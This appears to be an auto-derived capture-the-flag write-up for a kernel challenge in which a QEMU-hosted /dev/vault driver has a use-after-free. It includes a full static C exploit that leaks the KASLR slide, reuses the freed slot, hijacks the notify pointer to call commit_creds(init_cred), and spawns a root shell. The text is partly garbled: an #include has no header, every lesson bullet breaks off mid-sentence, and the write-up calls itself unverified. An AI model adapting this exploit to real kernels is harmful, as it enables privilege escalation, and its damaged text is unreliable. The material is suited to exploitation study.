# PWN#007 — Kernel Vault UAF Privilege Escalation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E403D9A10C2FBFF2`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/pwn/pwn007-kernel-vault.md
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/pwn/pwn007-kernel-vault.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

QEMU VM (qemu-system-x86_64, SMEP on, SMAP off, 256M RAM) boots a minimal busybox initramfs. The init script writes the flag to /root/flag.txt (mode 0400, owner root), scrubs itself, then drops to an unprivileged user shell. A built-in kernel driver vault registers /dev/vault as a misc device.

## Concept

The FREE ioctl frees both header->data_buf and header but leaves vault_lock[slot] pointing at the freed header — a classic dangling pointer / UAF. The slot can then be re-used via NOTIFY or READ against freed-and-reused memory.

## Objective

Reproduce the documented solution for PWN#007 — Kernel Vault UAF Privilege Escalation and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Driver reverse engineering
- Full exploit

## Tools

file

## Phases

### analysis: Driver reverse engineering

Symbols from nm vmlinux: The ioctl handler supports 6 commands. The per-slot header struct (0x20 bytes, kmalloc-32) is: KEY = 0x6f6f56e06f2d7f60 is a true constant (not relocated). The XOR target in ALLOC and the stored value in NOTIFY are both relocated by R_X86_64_32S relocations, so they track the runtime address of vault_default_notify even with KASLR on.

```c
struct vault_header {
    uint64_t enc_notify;   // offset 0x00: KEY ^ target_func_addr
    uint64_t arg;          // offset 0x08: first arg passed to target
    uint64_t size;         // offset 0x10: data_buf size
    void    *data_buf;     // offset 0x18: kmalloc'd data buffer
};
```

### exploitation: Full exploit

Compile: gcc -static -nostdlib -Os -s -fno-builtin -o pwn007_mini pwn007_mini.c

```c
// pwn007_mini.c — raw-syscall, no libc, 8.8KB static binary
#include 
#define STATIC_VAULT_IOCTL  0xffffffff8156efa0ULL
#define STATIC_COMMIT_CREDS 0xffffffff810a13b0ULL
#define STATIC_INIT_CRED    0xffffffff82851000ULL
#define KEY                 0x6f6f56e06f2d7f60ULL
#define A_ALLOC  0x40085601
#define A_FREE   0x40045602
#define A_WRITE  0x40105604
#define A_NOTIFY 0x40045605
#define A_GETNOT 0x80085606

static long sys_open(const char *p, int f) {
    long ret; __asm__ volatile("syscall":"=a"(ret):"0"(2),"D"(p),"S"(f):"rcx","r11","memory"); return ret;
}
static long sys_ioctl(int fd, unsigned long cmd, void *arg) {
    long ret; __asm__ volatile("syscall":"=a"(ret):"0"(16),"D"((long)fd),"S"(cmd),"d"(arg):"rcx","r11","memory"); return ret;
}
static long sys_write(int fd, const void *b, unsigned long n) {
    long ret; __asm__ volatile("syscall":"=a"(ret):"0"(1),"D"((long)fd),"S"(b),"d"(n):"rcx","r11","memory"); return ret;
}
static long sys_execve(const char *p, char *const argv[], char *const env[]) {
    long ret; __asm__ volatile("syscall":"=a"(ret):"0"(59),"D"(p),"S"(argv),"d"(env):"rcx","r11","memory"); return ret;
}
static long sys_getuid(void) {
    long ret; __asm__ volatile("syscall":"=a"(ret):"0"(102):"rcx","r11","memory"); return ret;
}
static void sys_exit(int code) {
    __asm__ volatile("syscall"::"a"(60),"D"((long)code)); __builtin_unreachable();
}
static void emit(const char *s) {
    unsigned long n = 0; while (((const volatile char*)s)[n]) n++;
    sys_write(1, s, n);
}

void _start(void) {
    int fd = (int)sys_open("/dev/vault", 2);
    if (fd < 0) { emit("open fail\n"); sys_exit(1); }

    uint64_t runtime_ioctl = 0;
    sys_ioctl(fd, A_GETNOT, &runtime_ioctl);
    uint64_t slide = runtime_ioctl - STATIC_VAULT_IOCTL;
    uint64_t commit = STATIC_COMMIT_CREDS + slide;
    uint64_t cred   = STATIC_INIT_CRED  + slide;

    struct { uint32_t slot; uint32_t size; } a = {0, 0x20};
    sys_ioctl(fd, A_ALLOC, &a);
    uint32_t slot = 0;
    sys_ioctl(fd, A_FREE, &slot);
    a.slot = 1; a.size = 0x20;
    sys_ioctl(fd, A_ALLOC, &a);

    uint64_t payload[2];
    payload[0] = KEY ^ commit;
    payload[1] = cred;
    struct { uint32_t slot; uint32_t len; uint64_t src; } w = {1, 16, (uint64_t)payload};
    sys_ioctl(fd, A_WRITE, &w);

    slot = 0;
    sys_ioctl(fd, A_NOTIFY, &slot);

    if (sys_getuid() == 0) {
        emit("root!\n");
        char *argv[] = {"/bin/sh", "-c", "id; cat /root/flag.txt", 0};
        char *envp[] = {0};
        sys_execve("/bin/sh", argv, envp);
    }
    sys_exit(1);
}
```

## Lessons Learned

- The vault driver's FREE handler frees the header and data buffer
- Because the header (0x20 bytes) and a size-0x20 data buffer come from
- The NOTIFY command's indirect call (x86_indirect_thunk_rdx) is
- KASLR is defeated by GET_NOTIFY, which returns the runtime address
- SMEP is on but irrelevant — we call a kernel function with a kernel

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/pwn/pwn007-kernel-vault.md`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/pwn/pwn007-kernel-vault.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
